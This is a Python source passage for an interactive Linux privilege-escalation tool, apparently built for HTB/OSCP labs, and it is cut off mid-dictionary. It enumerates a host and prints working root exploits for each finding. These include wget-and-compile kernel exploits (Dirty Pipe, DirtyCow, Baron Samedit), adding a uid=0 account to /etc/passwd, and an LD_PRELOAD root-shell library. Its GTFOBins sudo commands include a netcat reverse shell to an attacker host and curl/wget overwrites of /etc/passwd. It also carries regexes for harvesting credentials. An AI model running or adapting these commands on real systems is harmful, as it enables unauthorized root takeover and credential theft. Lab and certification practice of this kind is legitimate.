#!/usr/bin/env python3
"""markpeas v3.0 — HTB/OSCP privilege escalation wizard"""
from __future__ import annotations
import argparse, os, sys, subprocess, glob, re, shutil
from dataclasses import dataclass, field

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# optional loot module — gracefully absent if not installed
try:
    sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
    from loot.loot import Loot as _Loot
    _LOOT_AVAILABLE = True
except ImportError:
    _LOOT_AVAILABLE = False
    _Loot = None

# ─────────────────────────────────────────────────────────────────────────────
# COLOUR
# ─────────────────────────────────────────────────────────────────────────────
NO_COLOR = "--no-color" in sys.argv or not sys.stdout.isatty()
_ANSI_RE = re.compile(r'\033\[[0-9;]*m')
def _vis(s): return len(_ANSI_RE.sub('', s))

def _c(t, code): return t if NO_COLOR else f"\033[{code}m{t}\033[0m"
def RED(t):  return _c(t, "1;31")
def YEL(t):  return _c(t, "1;33")
def GRN(t):  return _c(t, "1;32")
def CYN(t):  return _c(t, "1;36")
def MAG(t):  return _c(t, "1;35")
def WHT(t):  return _c(t, "1;37")
def DIM(t):  return _c(t, "90")

class CmdOut(str):
    """Command stdout that remembers *why* it may be empty.

    Behaves as a plain str so existing `if not out:` checks keep working, but
    carries the failure mode so callers can tell "the box has no SUID binaries"
    apart from "the find timed out after 30s" — reporting the second as the
    first is how an enumerator lies to you on exactly the boxes that matter.
    """
    timed_out = False
    missing = False   # command not found on target
    rc = 0

    @classmethod
    def make(cls, text="", timed_out=False, missing=False, rc=0):
        o = cls(text)
        o.timed_out, o.missing, o.rc = timed_out, missing, rc
        return o


def run(cmd, timeout=20):
    """Run a shell command, returning CmdOut. Never raises."""
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True,
                           encoding="utf-8", errors="replace", timeout=timeout)
        out = (r.stdout or "").strip()
        # 127 == not found. Some shells also emit it on stderr only.
        missing = r.returncode == 127 or "command not found" in (r.stderr or "")
        return CmdOut.make(out, missing=missing, rc=r.returncode)
    except subprocess.TimeoutExpired as e:
        # Salvage whatever the command produced before we killed it.
        partial = e.stdout or ""
        if isinstance(partial, bytes):
            partial = partial.decode("utf-8", "replace")
        return CmdOut.make(partial.strip(), timed_out=True)
    except Exception:
        return CmdOut.make("")


def incomplete(out, what):
    """Print a warning when `out` is empty because the command failed, not
    because there was nothing to find. Returns True if it warned."""
    if getattr(out, "timed_out", False):
        print(f"  {YEL('[!]')}  {what}: timed out — results INCOMPLETE, "
              f"re-run this check manually")
        return True
    if getattr(out, "missing", False):
        print(f"  {YEL('[!]')}  {what}: required binary not present on target "
              f"— check skipped, not clean")
        return True
    return False

def section(title):
    bar = "─" * 60
    print("\n" + _c(f"╔{bar}╗", "1;96"))
    print(f"{_c('║', '1;96')}  {WHT(title)}")
    print(_c(f"╚{bar}╝", "1;96"))

def cmd_block(title, cmds):
    """Print a block of ready-to-run commands."""
    print(f"\n  {CYN('── ' + title)}")
    for c in cmds:
        print(f"    {DIM('$')} {c}")

# ─────────────────────────────────────────────────────────────────────────────
# STATE
# ─────────────────────────────────────────────────────────────────────────────
@dataclass
class State:
    lhost:  str    = "LHOST"
    lport:  str    = "4444"
    target: str    = ""
    exam:   bool   = False
    ran:    set    = field(default_factory=set)
    wins:   list   = field(default_factory=list)   # (level, confidence, label, detail, proof, cmds, step)
    _loot:  object = field(default=None, repr=False)
    _step:  int    = field(default=0, repr=False)

    def win(self, level, label, detail="", cmds=None, confidence="confirmed", proof=None):
        if any(w[2] == label for w in self.wins):
            return
        self.wins.append((level, confidence, label, detail, proof or [], cmds or [], self._step))
        if self._loot:
            self._loot.finding("markpeas", level, label, detail, cmds or [])

    def crit_count(self): return sum(1 for w in self.wins if w[0]=="crit")
    def high_count(self): return sum(1 for w in self.wins if w[0]=="high")
    def med_count(self):  return sum(1 for w in self.wins if w[0]=="med")

# ─────────────────────────────────────────────────────────────────────────────
# DATA
# ─────────────────────────────────────────────────────────────────────────────
GTFOBINS = {
    "bash","sh","dash","zsh","fish","python","python2","python3","perl","ruby",
    "lua","php","node","nodejs","awk","gawk","nawk","find","vim","vi","nano",
    "less","more","man","env","cp","mv","tee","dd","tar","zip","unzip","7z",
    "gzip","bzip2","nmap","wget","curl","ftp","tftp","socat","nc","netcat",
    "ssh","scp","rsync","git","apt","apt-get","pip","pip3","docker","podman",
    "mount","screen","tmux","strace","ltrace","gcc","make","openssl","base64",
    "xxd","od","sqlite3","mysql","psql","redis-cli","rpm","yum","dnf",
    "systemctl","journalctl","tcpdump","busybox","xargs","tclsh","expect",
    "kubectl","helm","pdb","gdb","ar","as","readelf","objcopy","jjs","irb",
}

DANGEROUS_CAPS = {
    "cap_setuid","cap_setgid","cap_sys_admin","cap_sys_ptrace",
    "cap_dac_override","cap_dac_read_search","cap_chown","cap_fowner",
    "cap_net_raw","cap_net_admin","cap_sys_rawio","cap_sys_module",
}

def _parse_kver(kstr: str) -> tuple:
    """Parse '5.15.0-91-generic' → (5, 15, 0)"""
    m = re.search(r'(\d+)\.(\d+)\.?(\d*)', kstr)
    if not m:
        return (0, 0, 0)
    return (int(m.group(1)), int(m.group(2)), int(m.group(3) or 0))

def _ubuntu_abi(kstr: str) -> int:
    """Extract Ubuntu ABI from '5.15.0-46-generic' → 46 (the distro patch suffix)."""
    m = re.search(r'\d+\.\d+\.\d+-(\d+)', kstr)
    return int(m.group(1)) if m else 0

# Ubuntu 20.04 HWE (5.15.0 series): ABI at which each CVE was backport-patched.
# Source: Ubuntu security notices (USN). If ABI >= value → PATCHED on this distro kernel.
_UBUNTU_515_PATCHED_AT = {
    "CVE-2022-0847": 25,   # Dirty Pipe — USN-5317-1, patched 5.15.0-25
    "CVE-2023-0386": 71,   # OverlayFS SUID — USN-5982-1, patched 5.15.0-71
}

def _read_first(path: str) -> str:
    try:
        return open(path, errors="replace").read().strip()
    except Exception:
        return ""

def _read_text(path: str) -> str:
    try:
        return open(path, errors="replace").read()
    except Exception:
        return ""

def _which(name: str) -> str:
    return run(f"command -v {name} 2>/dev/null")

def _is_suid(path: str) -> bool:
    try:
        st = os.stat(path)
        return bool(st.st_mode & 0o4000)
    except Exception:
        return False

def _kernel_cve_level(cve: str) -> str:
    if cve == "CVE-2022-0847":
        return "high"
    return "med"

def _kernel_cve_detail(cve: str, desc: str, os_rel: str) -> str:
    detail = f"{desc}. Version match only; confirm distro backports/patch level before exploiting."
    if os_rel:
        detail += f" OS: {os_rel}."
    if cve == "CVE-2023-0386":
        userns = _read_first("/proc/sys/kernel/unprivileged_userns_clone") or "unknown"
        overlay = "yes" if "overlay" in _read_first("/proc/filesystems") else "unknown"
        detail += f" userns_clone={userns}, overlayfs={overlay}."
    return detail

SUID_DIRECT_ROOT_SHELL = {
    "bash","sh","dash","zsh","find","vim","vi","less","more","awk","env",
    "python","python2","python3","perl","ruby","php","lua","node","nmap",
    "tar","strace","socat","screen","docker",
}

SUID_READ_WRITE_PRIMITIVE = {
    "cp","dd","tee","base64","xxd","od","openssl","sqlite3","mysql","tar",
}

CONFIDENCE_BADGE = {
    "confirmed": RED("CONFIRMED"),
    "likely": YEL("LIKELY"),
    "possible": CYN("POSSIBLE"),
    "manual": DIM("MANUAL"),
}

CONFIDENCE_RANK = {
    "confirmed": 0,
    "likely": 1,
    "possible": 2,
    "manual": 3,
}

def _proof_execstart_targets(unit_text: str) -> list[str]:
    targets = []
    for line in unit_text.splitlines():
        line = line.strip()
        if not line.startswith("ExecStart="):
            continue
        cmd = line.split("=", 1)[1].strip()
        if not cmd:
            continue
        first = cmd.split()[0].lstrip("-@:+!")
        if first.startswith("/"):
            targets.append(first)
    return targets

# Version-only kernel matching is noisy on patched distro kernels. Treat these
# as leads to verify, not confirmed root paths.
# (min_ver, max_ver_inclusive, cve, desc, cmds)
KERNEL_CVES = [
    ((2,6,30), (2,6,36), "CVE-2010-3904", "RDS protocol local root", [
        "searchsploit rds linux privilege",
    ]),
    ((2,6,22), (4,8,2),  "CVE-2016-5195", "DirtyCow — write to any read-only mapping", [
        "# Download + compile on target:",
        "wget https://raw.githubusercontent.com/dirtycow/dirtycow.github.io/master/dirtyc0w.c",
        "gcc -pthread dirtyc0w.c -o dirtyc0w -lcrypt && ./dirtyc0w /etc/passwd",
    ]),
    ((4,4,0),  (4,14,0), "CVE-2017-16995",  "eBPF arbitrary r/w — Ubuntu 16.04/17.04", [
        "searchsploit 'eBPF' linux privilege",
        "gcc exploit.c -o exploit && ./exploit",
    ]),
    ((4,4,0),  (4,13,0), "CVE-2017-1000112","UFO packet sk_buff UAF — Ubuntu 14.04/16.04/17.04", [
        "searchsploit 'CVE-2017-1000112'",
        "# github.com/xairy/kernel-exploits/tree/master/CVE-2017-1000112",
    ]),
    ((4,15,0), (4,18,19),"CVE-2018-18955",  "nested user namespace uid/gid mapping — local root", [
        "searchsploit 'CVE-2018-18955'",
    ]),
    ((4,10,0), (5,1,17), "CVE-2019-13272",  "PTRACE_TRACEME local root", [
        "searchsploit 'CVE-2019-13272'",
        "# github.com/bcoles/kernel-exploits/tree/master/CVE-2019-13272",
    ]),
    ((2,6,19), (5,12,12),"CVE-2021-22555",  "netfilter heap r/w — local root", [
        "cd /tmp && wget -q https://raw.githubusercontent.com/google/security-research/master/pocs/linux/cve-2021-22555/exploit.c",
        "gcc -o exploit exploit.c -lmnl && ./exploit",
    ]),
    ((5,8,0),  (5,16,10), "CVE-2022-0847", "Dirty Pipe — kernel 5.8.0–5.16.10, overwrite any file", [
        "uname -r  # confirm 5.8.0–5.16.10",
        "cd /tmp && wget -q https://raw.githubusercontent.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/main/exploit-1.c",
        "gcc exploit-1.c -o dirtypipe && ./dirtypipe",
        "# Or SUID bash via exploit-2:",
        "wget -q https://raw.githubusercontent.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/main/exploit-2.c",
        "gcc exploit-2.c -o dirtypipe2 && ./dirtypipe2 /usr/bin/sudo && /bin/bash -p",
    ]),
    ((5,4,0),  (6,1,99), "CVE-2023-0386", "OverlayFS SUID — needs user namespaces and unpatched OverlayFS", [
        "cat /proc/sys/kernel/unprivileged_userns_clone  # usually must be 1",
        "grep overlay /proc/filesystems",
        "cd /tmp && wget -q https://github.com/xkaneiki/CVE-2023-0386/archive/refs/heads/main.zip",
        "unzip main.zip && cd CVE-2023-0386-main && make && ./exploit",
    ]),
]

CRED_PATTERNS = [
    r'(?:password|passwd|pass|pwd)[ \t]*[=:][ \t]*["\']?([^\s"\'#;\n]{6,60})',
    r'(?:secret|token|api_key)[ \t]*[=:][ \t]*["\']?([^\s"\'#;\n]{6,60})',
    r'(?:db_pass|database_password|DB_PASSWORD)[ \t]*[=:][ \t]*["\']?([^\s"\'#;\n]{6,60})',
    r'mysql://[^:]+:([^@\s]{4,})@',
    r'postgresql://[^:]+:([^@\s]{4,})@',
]
NOISY = {
    "true","false","null","none","yes","no","","changeme","password","secret","example",
    # nsswitch / pam values
    "files","compat","nis","nisplus","ldap","dns","mdns","mdns4","mdns6","systemd","db","hesiod",
    # template placeholders
    "your_password","enter_password","insert_password","put_password_here",
}

SHELL_KEYWORDS = {
    "if","then","else","elif","fi","do","done","for","while","until",
    "case","esac","in","exit","return","cd","test","echo","read","set",
    "unset","export","source","local","trap","wait","break","continue",
    "shift","true","false","eval","exec","builtin","command",
    # common system usernames that appear in /etc/crontab username column
    "root","daemon","www-data","nobody","sync","bin","sys","mail",
    "man","lp","news","uucp","proxy","backup","list","irc","gnats",
    "syslog","messagebus","_apt","landscape","pollinate","sshd",
    # standard system utilities always in cron PATH — not PATH-hijackable
    "run-parts","anacron","invoke-rc.d","start","stop","restart","status",
    "start-stop-daemon","savelog","sendmail","logger","egrep","grep",
    "awk","sed","cut","sort","head","tail","cat","cp","rm","mv","ls",
    "chmod","chown","mkdir","touch","date","sleep","find","xargs",
    "dpkg","apt","rpm","yum","systemctl","service","update-rc.d",
}

CONFIG_NAMES = {
    "wp-config.php","config.php",".env","settings.php","configuration.php",
    "database.php","db.php","connection.php","config.inc.php","parameters.php",
    "app.yml","database.yml","secrets.yml","application.properties",
    "config.ini","config.cfg","credentials.php","connect.php",
    "db_config.php","config.local.php","local.php","db.inc.php",
}

STEPS = [
    ( 1, "System Info",    "kernel CVEs, users, passwd/shadow perms"),
    ( 2, "Sudo",           "NOPASSWD, GTFOBins, LD_PRELOAD"),
    ( 3, "SUID / SGID",    "GTFOBins hits, non-standard binaries"),
    ( 4, "Capabilities",   "dangerous caps → GTFOBins"),
    ( 5, "Cron Jobs",      "writable scripts, PATH hijack"),
    ( 6, "Credentials",    ".env / config / bash_history / SSH keys"),
    ( 7, "Writable Files", "writable PATH dirs, world-writable scripts"),
    ( 8, "Network / NFS",  "internal services, no_root_squash"),
    ( 9, "Groups",         "docker / lxd / disk / shadow group"),
    (10, "Processes",      "root processes running scripts/interpreters"),
    (11, "Tools",          "available binaries for living off the land"),
    (12, "Software CVEs",  "screen, exim, pkexec version checks"),
    (13, "Interesting Files", "backups, mail, KeePass, /root, /opt, named creds"),
    (14, "Systemd",        "services, timers, writable units, ExecStart targets"),
    (15, "pspy",           "live process monitor — catch hidden root crons (90s)"),
    (16, "Full Auto",      "run all checks"),
]

# ─────────────────────────────────────────────────────────────────────────────
# MAIN MENU
# ─────────────────────────────────────────────────────────────────────────────
def draw_menu(state: State):
    W = min(max(shutil_cols(), 80), 110)
    bar = "═" * W
    tick = "✓"

    print("\n" + _c(f"╔{bar}╗", "1;96"))
    _row(f"  markpeas v3.0  —  HTB/OSCP Privilege Escalation", "1;96", W)
    mode = "exam" if state.exam else "full"
    # split()[0] on empty output is an IndexError, and run() returns "" whenever
    # `id` is missing or times out — which killed the menu before it drew.
    _id_parts = (run('id') or "").split()
    id_short = _id_parts[0] if _id_parts else "unknown"
    _row(f"  user: {id_short}  |  lhost: {state.lhost}:{state.lport}  |  mode: {mode}", "90", W)

    if state.wins:
        _row("", "0", W)
        summary = (f"  findings: {RED(str(state.crit_count()) + ' CRIT')}  "
                   f"{YEL(str(state.high_count()) + ' HIGH')}  "
                   f"{DIM(str(state.med_count()) + ' MED')}")
        _row(summary, "0", W)

    print(_c(f"╠{bar}╣", "1;96"))
    _row("", "0", W)

    for num, label, hint in STEPS:
        ran     = num in state.ran
        mark    = f" {tick}" if ran else "  "
        num_s   = _c(f"[{num:>2}]", "90" if ran else "1;37")
        lbl_s   = _c(f"{label:<22}", "90" if ran else "1")
        hint_s  = _c(hint[:W-40], "90")
        ran_s   = _c(mark, "1;32") if ran else mark
        _row(f"  {num_s}{ran_s} {lbl_s}  {hint_s}", "0", W)

    _row("", "0", W)
    _row(f"  {DIM('[0]')}   Quick Wins  —  triage with confidence + next commands", "0", W)
    _row(f"  {DIM('[s]')}   Settings    —  set LHOST / LPORT", "0", W)
    _row("", "0", W)
    print(_c(f"╚{bar}╝", "1;96"))

def _row(text, code, W):
    if _vis(text) > W:
        text = text[:max(0, W - 1)]
    colored = _c(text, code) if code and code != "0" else text
    pad = " " * max(0, W - _vis(colored))
    print(f"{_c('║', '1;96')}{colored}{pad}{_c('║', '1;96')}")

def shutil_cols():
    try:
        return shutil.get_terminal_size((100, 24)).columns - 4
    except Exception:
        return 100

# ─────────────────────────────────────────────────────────────────────────────
# [1] SYSTEM INFO
# ─────────────────────────────────────────────────────────────────────────────
def step_system(state: State):
    section("[1] SYSTEM INFO")

    uid_line = run("id")
    kernel   = run("uname -r")
    os_rel   = (run("grep PRETTY_NAME /etc/os-release 2>/dev/null | cut -d= -f2 | tr -d '\"'")
                or run("head -1 /etc/issue 2>/dev/null"))

    print(f"  {DIM('id      :')}  {uid_line}")
    print(f"  {DIM('OS      :')}  {os_rel}")
    print(f"  {DIM('kernel  :')}  {kernel}")

    if "uid=0" in uid_line:
        state.win("crit", "Already root!", "You are uid=0. Nothing to escalate.")

    # Kernel CVEs
    kver = _parse_kver(kernel)
    abi  = _ubuntu_abi(kernel)
    is_ubuntu = "ubuntu" in os_rel.lower()
    for lo, hi, cve, desc, cmds in KERNEL_CVES:
        if lo <= kver <= hi:
            # Ubuntu ABI-level patch check: if we know Ubuntu patched this at a specific ABI,
            # we can be definitive instead of just saying "verify patches first".
            if is_ubuntu and kver == (5,15,0) and cve in _UBUNTU_515_PATCHED_AT:
                patch_abi = _UBUNTU_515_PATCHED_AT[cve]
                if abi >= patch_abi:
                    print(f"  {DIM('[✓]')}  {cve}  {DIM(f'PATCHED on this Ubuntu kernel (ABI {abi} >= {patch_abi})')}")
                    continue  # don't add to wins
                else:
                    # Below patch ABI — confirmed vulnerable on this distro kernel
                    resolved = [c.replace("LHOST", state.lhost) for c in cmds]
                    state.win("crit", f"Kernel CVE CONFIRMED VULNERABLE: {kernel} — {cve}",
                              f"{desc}. Ubuntu ABI {abi} < patched ABI {patch_abi}.",
                              resolved, confidence="confirmed",
                              proof=["uname -r", "cat /etc/os-release 2>/dev/null"])
                    print(f"  {RED('[!!!]')}  {cve}  {desc}  {DIM(f'Ubuntu ABI {abi} < patch ABI {patch_abi} — VULNERABLE')}")
                    continue
            resolved = [c.replace("LHOST", state.lhost) for c in cmds]
            level = _kernel_cve_level(cve)
            detail = _kernel_cve_detail(cve, desc, os_rel)
            state.win(level, f"Possible kernel CVE: {kernel} — {cve}", detail, resolved,
                      confidence="possible",
                      proof=["uname -r", "cat /etc/os-release 2>/dev/null", "searchsploit " + cve])
            mark = YEL("[CVE?]") if level == "high" else CYN("[CVE?]")
            print(f"  {mark}  {cve}  {desc}  {DIM('(possible — verify distro patch level)')}")

    # Users with shells
    print()
    try:
        for line in open("/etc/passwd").read().splitlines():
            p = line.split(":")
            if len(p) < 7: continue
            uid = int(p[2]) if p[2].isdigit() else -1
            shell = p[6]
            if uid == 0 and p[0] != "root":
                state.win("crit", f"uid=0 account: {p[0]}",
                          f"Account '{p[0]}' has uid=0 — same as root. Switch to it with su.",
                          [f"su {p[0]}  # uid=0 non-root account"])
            if uid >= 1000 and shell not in ("/bin/false","/usr/sbin/nologin","/sbin/nologin",""):
                print(f"  {DIM('[u]')}  {WHT(p[0]):<16}  uid={uid}  home={p[5]}  shell={shell}")
    except Exception:
        pass

    # /etc/shadow
    if os.access("/etc/shadow", os.R_OK):
        state.win("crit", "/etc/shadow readable",
                  "Shadow file is world-readable. Dump hashes and crack offline with hashcat.",
                  ["cat /etc/shadow",
                   "# copy to kali → hashcat -m 1800 hashes.txt rockyou.txt",
                   "# or: john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt"],
                  proof=["ls -l /etc/shadow"])
        print(f"  {RED('[!!!]')}  /etc/shadow READABLE")
        cmd_block("exploit", ["cat /etc/shadow",
                               "# crack with hashcat -m 1800  or  john"])

    # /etc/passwd writable
    if os.access("/etc/passwd", os.W_OK):
        state.win("crit", "/etc/passwd writable",
                  "/etc/passwd is writable. Append a new uid=0 user with a known password hash.",
                  ["openssl passwd -1 -salt xyz hacked123",
                   "echo 'pwn:HASH:0:0:root:/root:/bin/bash' >> /etc/passwd",
                   "su pwn  # password: hacked123"],
                  proof=["ls -l /etc/passwd", "test -w /etc/passwd && echo writable"])
        print(f"  {RED('[!!!]')}  /etc/passwd WRITABLE")
        phash = run("openssl passwd -1 -salt xyz hacked123 2>/dev/null") or "HASH"
        cmd_block("exploit", [
            f"echo 'pwn:{phash}:0:0:root:/root:/bin/bash' >> /etc/passwd",
            "su pwn   # pw: hacked123",
        ])


# ─────────────────────────────────────────────────────────────────────────────
# [2] SUDO
# ─────────────────────────────────────────────────────────────────────────────
def step_sudo(state: State):
    section("[2] SUDO")
    _parse_sudoers_context(state)

    sudo_ver_str = run("sudo --version 2>/dev/null | head -1")
    if sudo_ver_str:
        sv = _parse_kver(sudo_ver_str)
        if (0,0,0) < sv < (1,8,28):
            state.win("high", f"Possible sudo CVE-2019-14287 ({sudo_ver_str.strip()})",
                      "Version match only. Exploitable only with a sudoers Runas restriction such as !root.",
                      ["sudo -u#-1 /bin/bash",
                       "sudo -u#4294967295 /bin/bash"],
                      confidence="possible",
                      proof=["sudo --version", "sudo -l"])
            print(f"  {YEL('[CVE?]')}  {sudo_ver_str.strip()}  →  CVE-2019-14287 possible; verify sudoers Runas")
        if (1,8,2) <= sv < (1,9,5):
            state.win("high", f"Possible sudo CVE-2021-3156 Baron Samedit ({sudo_ver_str.strip()})",
                      "Version match only. Confirm distro patch level before treating as exploitable.",
                      ["cd /tmp && wget -q https://raw.githubusercontent.com/blasty/CVE-2021-3156/main/exploit.c",
                       "gcc exploit.c -o baron && ./baron"],
                      confidence="possible",
                      proof=["sudo --version", "dpkg -l sudo 2>/dev/null || rpm -q sudo 2>/dev/null"])
            print(f"  {YEL('[CVE?]')}  {sudo_ver_str.strip()}  →  CVE-2021-3156 possible; verify package patch")
        if sv >= (1,9,5):
            print(f"  {DIM('sudo:')}  {sudo_ver_str.strip()}")

    out = run("sudo -l -n 2>/dev/null")  # -n = non-interactive, never prompt for password
    if not out:
        print(f"  {DIM('[-]')}  sudo -l: no NOPASSWD entries (password required or sudo absent)")
        print(f"       {DIM('Try manually if you know the password:')}")
        cmd_block("manual check", ["sudo -l",
                                    "sudo -l -U $(whoami) 2>/dev/null"])
        return

    print(out)
    print()

    sudo_lines = out.splitlines()
    ld_env_keep = any(
        "env_keep" in line.lower()
        and ("ld_preload" in line.lower() or "ld_library_path" in line.lower())
        for line in sudo_lines
    )
    nopasswd_lines = [line for line in sudo_lines if "nopasswd" in line.lower()]
    if ld_env_keep:
        level = "crit" if nopasswd_lines else "high"
        label = "sudo LD_PRELOAD abuse" if level == "crit" else "Possible sudo LD_PRELOAD abuse"
        detail = (
            "sudo keeps LD_PRELOAD/LD_LIBRARY_PATH and has NOPASSWD commands."
            if level == "crit"
            else "sudo keeps LD_PRELOAD/LD_LIBRARY_PATH, but no NOPASSWD command was confirmed."
        )
        state.win(level, label, detail, [
            "# compile evil shared library:",
            "cat > /tmp/e.c << 'EOF'",
            "#include <stdlib.h>",
            "#include <unistd.h>",
            "void __attribute__((constructor)) f(){setuid(0);setgid(0);system(\"/bin/bash\");}",
            "EOF",
            "gcc -shared -fPIC /tmp/e.c -o /tmp/e.so",
            "sudo LD_PRELOAD=/tmp/e.so <allowed_binary>",
        ], confidence="confirmed" if level == "crit" else "likely",
           proof=["sudo -l", "sudo -V | grep -i 'env_keep\\|ld_preload\\|ld_library_path'"])
        mark = RED("[!!!]") if level == "crit" else YEL("[!!]")
        print(f"  {mark}  LD_PRELOAD/LD_LIBRARY_PATH kept by sudo")
        cmd_block("exploit" if level == "crit" else "verify", [
            "cat > /tmp/e.c << 'EOF'",
            "#include <stdlib.h>",
            "#include <unistd.h>",
            "void __attribute__((constructor)) f(){setuid(0);setgid(0);system(\"/bin/bash\");}",
            "EOF",
            "gcc -shared -fPIC /tmp/e.c -o /tmp/e.so",
            "sudo LD_PRELOAD=/tmp/e.so <allowed_binary>",
        ])

    for line in out.splitlines():
        ll = line.lower()
        if "nopasswd" not in ll:
            continue

        _analyse_sudo_targets(line, state)

        # Extract binaries
        for word in line.split():
            b = os.path.basename(word.strip("(),"))
            bl = b.lower()
            if bl not in GTFOBINS or "/" not in word:
                continue
            exploit_cmds = _sudo_exploit(bl, word.strip("(),"), state)
            if exploit_cmds:
                state.win("crit", f"sudo GTFOBins: {b}",
                          f"sudo NOPASSWD on {b} — GTFOBins vector for instant root shell.", exploit_cmds,
                          proof=["sudo -l", f"sudo -n {word.strip('(),')} --help 2>/dev/null || true"])
                print(f"  {RED('[!!!]')}  sudo {b} — GTFOBins hit")
                cmd_block(f"exploit ({b})", exploit_cmds)
                print(f"  {DIM('ref: gtfobins.github.io/gtfobins/' + bl + '/#sudo')}")


def _analyse_sudo_targets(line: str, state: State) -> None:
    """Catch the sudo wins GTFOBins name-matching misses.

    The GTFOBins path only fires when the allowed binary's basename is a known
    entry, so `sudo /opt/scripts/backup.sh` — the single most common OSCP sudo
    win — was dropped silently. Custom scripts are exploitable when we can write
    the script, write its directory, or influence a relative command inside it.
    """
    for word in line.split():
        target = word.strip("(),")
        if not target.startswith("/"):
            continue

        if "*" in target:
            state.win("high", f"sudo wildcard: {target}",
                      "NOPASSWD rule contains a wildcard — argument injection may let you "
                      "reach files or flags the rule never intended to allow.",
                      [f"sudo -n {target.replace('*', '/etc/shadow')}",
                       "# or point the wildcard at a path you control",
                       "# see: gtfobins wildcard / tar --checkpoint-action tricks"],
                      confidence="possible", proof=["sudo -l"])
            print(f"  {YEL('[!]')}  sudo wildcard rule: {target}")
            continue

        if not os.path.exists(target):
            continue

        parent = os.path.dirname(target) or "/"
        writable_file = os.access(target, os.W_OK)
        writable_dir = os.access(parent, os.W_OK)

        if writable_file:
            state.win("crit", f"sudo runs a WRITABLE file: {target}",
                      "You can rewrite the very binary/script sudo will run as root. "
                      "Instant root — no GTFOBins needed.",
                      [f"cp {target} /tmp/{os.path.basename(target)}.bak",
                       f"printf '#!/bin/bash\\nchmod +s /bin/bash\\n' > {target}",
                       f"sudo -n {target}",
                       "/bin/bash -p",
                       f"cp /tmp/{os.path.basename(target)}.bak {target}  # restore"],
                      confidence="confirmed",
                      proof=[f"ls -la {target}", "sudo -l"])
            print(f"  {RED('[!!!]')}  sudo target is writable: {target}")
            continue

        if writable_dir:
            state.win("high", f"sudo target in WRITABLE dir: {target}",
                      f"You can write to {parent}, so you may be able to replace or "
                      "shadow the sudo-executed file (move-and-replace).",
                      [f"mv {target} {target}.orig",
                       f"printf '#!/bin/bash\\nchmod +s /bin/bash\\n' > {target}",
                       f"chmod +x {target}", f"sudo -n {target}", "/bin/bash -p"],
                      confidence="likely", proof=[f"ls -lad {parent}"])
            print(f"  {YEL('[!]')}  sudo target sits in a writable dir: {parent}")
            continue

        # Readable script: look for relative commands we can hijack via PATH.
        if os.access(target, os.R_OK) and os.path.isfile(target):
            head = _read_text(target)[:400]
            if head.startswith("#!"):
                rel = set()
                for m in re.finditer(r'^\s*([a-zA-Z][\w.-]*)\s', head, re.M):
                    word2 = m.group(1)
                    if word2 in SHELL_KEYWORDS or "/" in word2:
                        continue
                    rel.add(word2)
                if rel:
                    names = ", ".join(sorted(rel)[:6])
                    state.win("high", f"sudo script uses relative commands: {target}",
                              f"Script calls {names} without an absolute path. If sudo keeps "
                              "your PATH (no secure_path, or SETENV), you control what runs as root.",
                              ["cd /tmp",
                               f"printf '#!/bin/bash\\nchmod +s /bin/bash\\n' > /tmp/{sorted(rel)[0]}",
                               f"chmod +x /tmp/{sorted(rel)[0]}",
                               f"sudo -n PATH=/tmp:$PATH {target}",
                               "/bin/bash -p"],
                              confidence="possible",
                              proof=[f"cat {target}", "sudo -l | grep -i secure_path"])
                    print(f"  {YEL('[!]')}  sudo script calls relative commands: {names}")


def _sudo_exploit(name: str, full_path: str, state: State) -> list[str]:
    lh, lp = state.lhost, state.lport
    shells = {
        "find":    [f"sudo {full_path} . -exec /bin/sh \\; -quit"],
        "vim":     [f"sudo {full_path} -c ':!/bin/bash'"],
        "vi":      [f"sudo {full_path} -c ':!/bin/bash'"],
        "less":    [f"sudo {full_path} /etc/passwd", "  # then type: !/bin/bash"],
        "more":    [f"sudo {full_path} /etc/passwd", "  # then type: !/bin/bash"],
        "man":     [f"sudo {full_path} man", "  # then type: !/bin/bash"],
        "awk":     [f"sudo {full_path} 'BEGIN {{system(\"/bin/bash\")}}'"],
        "nmap":    [f"echo 'os.execute(\"/bin/bash\")' > /tmp/nmap.nse",
                    f"sudo {full_path} --script=/tmp/nmap.nse"],
        "env":     [f"sudo {full_path} /bin/bash"],
        "tee":     [f"echo 'pwn::0:0::/root:/bin/bash' | sudo {full_path} -a /etc/passwd",
                    "su pwn"],
        "tar":     [f"sudo {full_path} -cf /dev/null /dev/null --checkpoint=1 "
                    f"--checkpoint-action=exec=/bin/bash"],
        "python":  [f"sudo {full_path} -c 'import os; os.system(\"/bin/bash\")'"],
        "python2": [f"sudo {full_path} -c 'import os; os.system(\"/bin/bash\")'"],
        "python3": [f"sudo {full_path} -c 'import os; os.system(\"/bin/bash\")'"],
        "perl":    [f"sudo {full_path} -e 'exec \"/bin/bash\";'"],
        "ruby":    [f"sudo {full_path} -e 'exec \"/bin/bash\"'"],
        "php":     [f"sudo {full_path} -r 'system(\"/bin/bash\");'"],
        "lua":     [f"sudo {full_path} -e 'os.execute(\"/bin/bash\")'"],
        "bash":    [f"sudo {full_path}"],
        "sh":      [f"sudo {full_path}"],
        "dash":    [f"sudo {full_path}"],
        "cp":      ["# overwrite /etc/passwd or sudoers",
                    f"echo 'pwn::0:0::/root:/bin/bash' > /tmp/passwd",
                    f"sudo {full_path} /tmp/passwd /etc/passwd"],
        "dd":      [f"echo 'pwn::0:0::/root:/bin/bash' | sudo {full_path} of=/etc/passwd"],
        "wget":    [f"# host malicious passwd on {lh}:80",
                    f"sudo {full_path} http://{lh}/passwd -O /etc/passwd"],
        "curl":    [f"sudo {full_path} http://{lh}/passwd -o /etc/passwd"],
        "git":     [f"sudo {full_path} -p help config",
                    "  # type: !/bin/bash"],
        "socat":   [f"sudo {full_path} stdin exec:/bin/bash"],
        "nc":      [f"sudo {full_path} -e /bin/bash {lh} {lp}"],
        "screen":  [f"sudo {full_path} /bin/bash"],
        "tmux":    [f"sudo {full_path} new-session /bin/bash"],
        "strace":  [f"sudo {full_path} -o /dev/null /bin/bash"],
        "docker":  [f"sudo {full_path} run -v /:/mnt --rm -it alpine chroot /mnt sh"],
        "openssl": [f"sudo {full_path} req -x509 -newkey rsa:2048 -keyout /etc/passwd "
                    "  # (can write to arbitrary file via -out)"],
        "apt":     [f"sudo {full_path} changelog apt",
                    "  # type: !/bin/bash"],
        "apt-get": [f"sudo {full_path} changelog apt",
